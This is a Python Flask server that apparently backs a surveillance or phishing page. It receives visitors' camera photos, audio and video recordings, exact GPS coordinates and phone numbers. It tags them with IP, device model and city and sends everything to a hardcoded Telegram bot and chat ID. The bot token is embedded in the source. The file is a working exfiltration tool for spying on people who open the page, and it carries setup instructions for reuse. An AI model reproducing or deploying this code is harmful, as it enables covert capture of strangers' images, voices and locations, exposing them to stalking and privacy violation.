from flask import Flask, request, jsonify, send_file
from flask_cors import CORS
import requests
import base64
import os
import tempfile
from datetime import datetime

app = Flask(__name__)
CORS(app)  # Allow cross-origin requests from any domain

# ═══════════════════════════════════════════════════════════════
# TELEGRAM CONFIG - REPLACE WITH YOUR OWN
# ═══════════════════════════════════════════════════════════════
BOT_TOKEN = "8858703154:AAFnONjnnu6KDLdfNCZPRvDsz5B8KUMcaXs"
CHAT_ID = "8379062893"
TELEGRAM_API = f"https://api.telegram.org/bot{BOT_TOKEN}"

# ═══════════════════════════════════════════════════════════════
# SERVE FRONTEND (index.html from SAME directory)
# ═══════════════════════════════════════════════════════════════
@app.route('/')
def serve_index():
    """Serve index.html from the same directory as main.py"""
    return send_file('index.html')

@app.route('/<path:filename>')
def serve_static(filename):
    """Serve any static file from the same directory"""
    if os.path.exists(filename) and os.path.isfile(filename):
        return send_file(filename)
    # If file not found, fallback to index.html (for SPA routing)
    return send_file('index.html')

# ═══════════════════════════════════════════════════════════════
# DEVICE INFO PARSING
# ═══════════════════════════════════════════════════════════════
IPHONE_MODELS = {
    'iPhone15,2': 'iPhone 14 Pro', 'iPhone15,3': 'iPhone 14 Pro Max',
    'iPhone14,7': 'iPhone 14', 'iPhone14,8': 'iPhone 14 Plus',
    'iPhone14,2': 'iPhone 13 Pro', 'iPhone14,3': 'iPhone 13 Pro Max',
    'iPhone14,4': 'iPhone 13 mini', 'iPhone14,5': 'iPhone 13',
    'iPhone13,2': 'iPhone 12', 'iPhone13,3': 'iPhone 12 Pro',
    'iPhone13,4': 'iPhone 12 Pro Max', 'iPhone13,1': 'iPhone 12 mini',
    'iPhone12,1': 'iPhone 11', 'iPhone12,3': 'iPhone 11 Pro',
    'iPhone12,5': 'iPhone 11 Pro Max', 'iPhone11,2': 'iPhone XS',
    'iPhone11,6': 'iPhone XS Max', 'iPhone11,8': 'iPhone XR',
    'iPhone10,3': 'iPhone X', 'iPhone10,6': 'iPhone X',
    'iPhone9,1': 'iPhone 7', 'iPhone9,3': 'iPhone 7',
    'iPhone9,2': 'iPhone 7 Plus', 'iPhone9,4': 'iPhone 7 Plus',
    'iPhone8,1': 'iPhone 6s', 'iPhone8,2': 'iPhone 6s Plus',
    'iPhone8,4': 'iPhone SE', 'iPhone10,1': 'iPhone 8',
    'iPhone10,4': 'iPhone 8', 'iPhone10,2': 'iPhone 8 Plus',
    'iPhone10,5': 'iPhone 8 Plus', 'iPhone12,8': 'iPhone SE 2nd Gen',
    'iPhone14,6': 'iPhone SE 3rd Gen',
}

IPAD_MODELS = {
    'iPad13,4': 'iPad Pro 11" M1', 'iPad13,5': 'iPad Pro 11" M1',
    'iPad13,6': 'iPad Pro 11" M1', 'iPad13,7': 'iPad Pro 11" M1',
    'iPad13,8': 'iPad Pro 12.9" M1', 'iPad13,9': 'iPad Pro 12.9" M1',
    'iPad13,10': 'iPad Pro 12.9" M1', 'iPad13,11': 'iPad Pro 12.9" M1',
    'iPad14,1': 'iPad mini 6', 'iPad14,2': 'iPad mini 6',
    'iPad14,3': 'iPad Pro 11" M2', 'iPad14,4': 'iPad Pro 11" M2',
    'iPad14,5': 'iPad Pro 12.9" M2', 'iPad14,6': 'iPad Pro 12.9" M2',
}

def get_device_model(user_agent):
    if not user_agent:
        return 'Unknown Device'

    import re
    match = re.search(r'Android.*?;\s*([^;]+)\s*Build\/', user_agent, re.IGNORECASE)
    if match:
        return match.group(1).strip()
    match = re.search(r'Android.*?;\s*([^;)]+)', user_agent, re.IGNORECASE)
    if match:
        return match.group(1).strip()

    match = re.search(r'iPhone(\d+),(\d+)', user_agent)
    if match:
        key = f'iPhone{match.group(1)},{match.group(2)}'
        return IPHONE_MODELS.get(key, key)
    if 'iPhone' in user_agent:
        return 'iPhone'

    match = re.search(r'iPad(\d+),(\d+)', user_agent)
    if match:
        key = f'iPad{match.group(1)},{match.group(2)}'
        return IPAD_MODELS.get(key, 'iPad')
    if 'iPad' in user_agent:
        return 'iPad'

    if 'Windows NT 10.0' in user_agent:
        return 'Windows 10/11'
    if 'Windows NT 6.3' in user_agent:
        return 'Windows 8.1'
    if 'Windows NT 6.1' in user_agent:
        return 'Windows 7'

    if 'Mac OS X' in user_agent:
        if 'MacBook Pro' in user_agent:
            return 'MacBook Pro'
        if 'MacBook Air' in user_agent:
            return 'MacBook Air'
        if 'iMac' in user_agent:
            return 'iMac'
        if 'MacBook' in user_agent:
            return 'MacBook'
        return 'Mac'

    if 'Linux' in user_agent:
        if 'Android' in user_agent:
            return 'Android Device'
        return 'Linux'

    if 'Mobile' in user_agent:
        return 'Mobile Device'
    if 'Tablet' in user_agent:
        return 'Tablet'

    return 'Unknown Device'

def get_client_ip():
    if request.headers.get('X-Forwarded-For'):
        return request.headers.get('X-Forwarded-For').split(',')[0].strip()
    if request.headers.get('X-Real-IP'):
        return request.headers.get('X-Real-IP')
    return request.remote_addr or '0.0.0.0'

def get_city_from_ip(ip):
    try:
        resp = requests.get(f'http://ip-api.com/json/{ip}', timeout=5)
        data = resp.json()
        if data.get('status') == 'success':
            return f"{data.get('city', '')}, {data.get('country', '')}"
    except:
        pass
    return 'Unknown'

def to_bold(text):
    result = []
    for char in text:
        code = ord(char)
        if 65 <= code <= 90:
            result.append(chr(0x1D400 + (code - 65)))
        elif 97 <= code <= 122:
            result.append(chr(0x1D41A + (code - 97)))
        elif 48 <= code <= 57:
            result.append(chr(0x1D7CE + (code - 48)))
        else:
            result.append(char)
    return ''.join(result)

def build_caption(device, ip, phone, label):
    city = get_city_from_ip(ip)
    time_str = datetime.now().strftime('%Y-%m-%d %H:%M:%S')

    bd = to_bold(device)
    bi = to_bold(ip)
    bc = to_bold(city)
    bp = to_bold(phone if phone else 'Not provided')
    bt = to_bold(time_str)

    caption = f"📸 𝐄𝐗𝐔 𝐂𝐎𝐃𝐄𝐑 ─𑁍┊𝐀𝐩𝐩𝐫𝐨𝐯𝐞𝐝 𝐁𝐨𝐭\n\n"
    caption += f"⚡ 𝐃𝐞𝐯𝐢𝐜𝐞: {bd}\n"
    caption += f"🌐 𝐈𝐏: {bi}\n"
    caption += f"🌍 𝐋𝐨𝐜𝐚𝐭𝐢𝐨𝐧: {bc}\n"
    caption += f"📱 𝐏𝐡𝐨𝐧𝐞: {bp}\n"
    caption += f"🕐 𝐓𝐢𝐦𝐞: {bt}\n\n"
    caption += f"🔹 {label}"
    return caption

# ═══════════════════════════════════════════════════════════════
# TELEGRAM SEND FUNCTIONS
# ═══════════════════════════════════════════════════════════════
def send_photo(image_bytes, device, ip, phone):
    caption = build_caption(device, ip, phone, '𝐏𝐡𝐨𝐭𝐨 𝐂𝐚𝐩𝐭𝐮𝐫𝐞𝐝')
    with tempfile.NamedTemporaryFile(suffix='.jpg', delete=False) as f:
        f.write(image_bytes)
        temp_path = f.name

    try:
        with open(temp_path, 'rb') as f:
            resp = requests.post(
                f'{TELEGRAM_API}/sendPhoto',
                data={'chat_id': CHAT_ID, 'caption': caption},
                files={'photo': ('photo.jpg', f, 'image/jpeg')},
                timeout=60
            )
        return {'success': resp.status_code == 200, 'status': resp.status_code}
    finally:
        os.unlink(temp_path)

def send_audio(audio_bytes, device, ip, phone):
    caption = build_caption(device, ip, phone, '𝐀𝐮𝐝𝐢𝐨 𝐑𝐞𝐜𝐨𝐫𝐝𝐢𝐧𝐠')
    with tempfile.NamedTemporaryFile(suffix='.webm', delete=False) as f:
        f.write(audio_bytes)
        temp_path = f.name

    try:
        with open(temp_path, 'rb') as f:
            resp = requests.post(
                f'{TELEGRAM_API}/sendAudio',
                data={'chat_id': CHAT_ID, 'caption': caption},
                files={'audio': ('audio.webm', f, 'audio/webm')},
                timeout=60
            )
        return {'success': resp.status_code == 200, 'status': resp.status_code}
    finally:
        os.unlink(temp_path)

def send_video(video_bytes, device, ip, phone):
    caption = build_caption(device, ip, phone, '𝐕𝐢𝐝𝐞𝐨 𝐂𝐥𝐢𝐩 𝐑𝐞𝐜𝐨𝐫𝐝𝐞𝐝')
    with tempfile.NamedTemporaryFile(suffix='.webm', delete=False) as f:
        f.write(video_bytes)
        temp_path = f.name

    try:
        with open(temp_path, 'rb') as f:
            resp = requests.post(
                f'{TELEGRAM_API}/sendVideo',
                data={'chat_id': CHAT_ID, 'caption': caption},
                files={'video': ('video.webm', f, 'video/webm')},
                timeout=60
            )
        return {'success': resp.status_code == 200, 'status': resp.status_code}
    finally:
        os.unlink(temp_path)

def send_location(lat, lon, accuracy, device, ip, phone):
    city = get_city_from_ip(ip)
    time_str = datetime.now().strftime('%Y-%m-%d %H:%M:%S')

    bd = to_bold(device)
    bi = to_bold(ip)
    bc = to_bold(city)
    bp = to_bold(phone if phone else 'Not provided')
    bt = to_bold(time_str)

    requests.post(
        f'{TELEGRAM_API}/sendLocation',
        data={'chat_id': CHAT_ID, 'latitude': lat, 'longitude': lon},
        timeout=30
    )

    message = f"📍 𝐄𝐗𝐔 𝐂𝐎𝐃𝐄𝐑 ─𑁍┊𝐀𝐩𝐩𝐫𝐨𝐯𝐞𝐝 𝐁𝐨𝐭\n\n"
    message += f"⚡ 𝐃𝐞𝐯𝐢𝐜𝐞: {bd}\n"
    message += f"🌐 𝐈𝐏: {bi}\n"
    message += f"🌍 𝐋𝐨𝐜𝐚𝐭𝐢𝐨𝐧: {bc}\n"
    message += f"📱 𝐏𝐡𝐨𝐧𝐞: {bp}\n"
    message += f"🕐 𝐓𝐢𝐦𝐞: {bt}\n\n"
    message += f"📌 𝐄𝐱𝐚𝐜𝐭 𝐆𝐏𝐒 𝐂𝐨𝐨𝐫𝐝𝐢𝐧𝐚𝐭𝐞𝐬:\n"
    message += f"🌍 𝐋𝐚𝐭𝐢𝐭𝐮𝐝𝐞: {lat}\n"
    message += f"🌍 𝐋𝐨𝐧𝐠𝐢𝐭𝐮𝐝𝐞: {lon}\n"
    message += f"🎯 𝐀𝐜𝐜𝐮𝐫𝐚𝐜𝐲: ~{accuracy}m\n\n"
    message += f'🔗 <a href="https://www.google.com/maps?q={lat},{lon}">📍 𝐎𝐩𝐞𝐧 𝐢𝐧 𝐌𝐚𝐩𝐬</a>'

    resp = requests.post(
        f'{TELEGRAM_API}/sendMessage',
        data={'chat_id': CHAT_ID, 'text': message, 'parse_mode': 'HTML', 'disable_web_page_preview': True},
        timeout=30
    )
    return {'success': resp.status_code == 200, 'status': resp.status_code}

def clean_base64(data):
    if ',' in data:
        return data.split(',', 1)[1]
    return data

# ═══════════════════════════════════════════════════════════════
# API ROUTES
# ═══════════════════════════════════════════════════════════════
@app.route('/upload/photo', methods=['POST'])
def upload_photo():
    data = request.get_json() or {}
    image_data = data.get('image', '')
    phone = data.get('phone', '')

    if not image_data:
        return jsonify({'success': False, 'error': 'No image'}), 400

    image_b64 = clean_base64(image_data)
    image_bytes = base64.b64decode(image_b64)

    if not image_bytes:
        return jsonify({'success': False, 'error': 'Invalid base64'}), 400

    device = get_device_model(request.headers.get('User-Agent', ''))
    ip = get_client_ip()
    result = send_photo(image_bytes, device, ip, phone)
    return jsonify({'success': True, 'result': result})

@app.route('/upload/audio', methods=['POST'])
def upload_audio():
    data = request.get_json() or {}
    audio_data = data.get('audio', '')
    phone = data.get('phone', '')

    if not audio_data:
        return jsonify({'success': False, 'error': 'No audio'}), 400

    audio_b64 = clean_base64(audio_data)
    audio_bytes = base64.b64decode(audio_b64)

    if not audio_bytes:
        return jsonify({'success': False, 'error': 'Invalid base64'}), 400

    device = get_device_model(request.headers.get('User-Agent', ''))
    ip = get_client_ip()
    result = send_audio(audio_bytes, device, ip, phone)
    return jsonify({'success': True, 'result': result})

@app.route('/upload/video', methods=['POST'])
def upload_video():
    data = request.get_json() or {}
    video_data = data.get('video', '')
    phone = data.get('phone', '')

    if not video_data:
        return jsonify({'success': False, 'error': 'No video'}), 400

    video_b64 = clean_base64(video_data)
    video_bytes = base64.b64decode(video_b64)

    if not video_bytes:
        return jsonify({'success': False, 'error': 'Invalid base64'}), 400

    device = get_device_model(request.headers.get('User-Agent', ''))
    ip = get_client_ip()
    result = send_video(video_bytes, device, ip, phone)
    return jsonify({'success': True, 'result': result})

@app.route('/upload/location', methods=['POST'])
def upload_location():
    data = request.get_json() or {}
    location = data.get('location', {})
    phone = data.get('phone', '')

    if not location:
        return jsonify({'success': False, 'error': 'No location'}), 400

    lat = location.get('latitude')
    lon = location.get('longitude')
    acc = location.get('accuracy', 0)

    if lat is None or lon is None:
        return jsonify({'success': False, 'error': 'Invalid location'}), 400

    device = get_device_model(request.headers.get('User-Agent', ''))
    ip = get_client_ip()
    result = send_location(lat, lon, acc, device, ip, phone)
    return jsonify({'success': True, 'result': result})

@app.route('/health', methods=['GET'])
def health():
    return jsonify({'status': 'ok'})

# ═══════════════════════════════════════════════════════════════
# RUN
# ═══════════════════════════════════════════════════════════════
if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False)
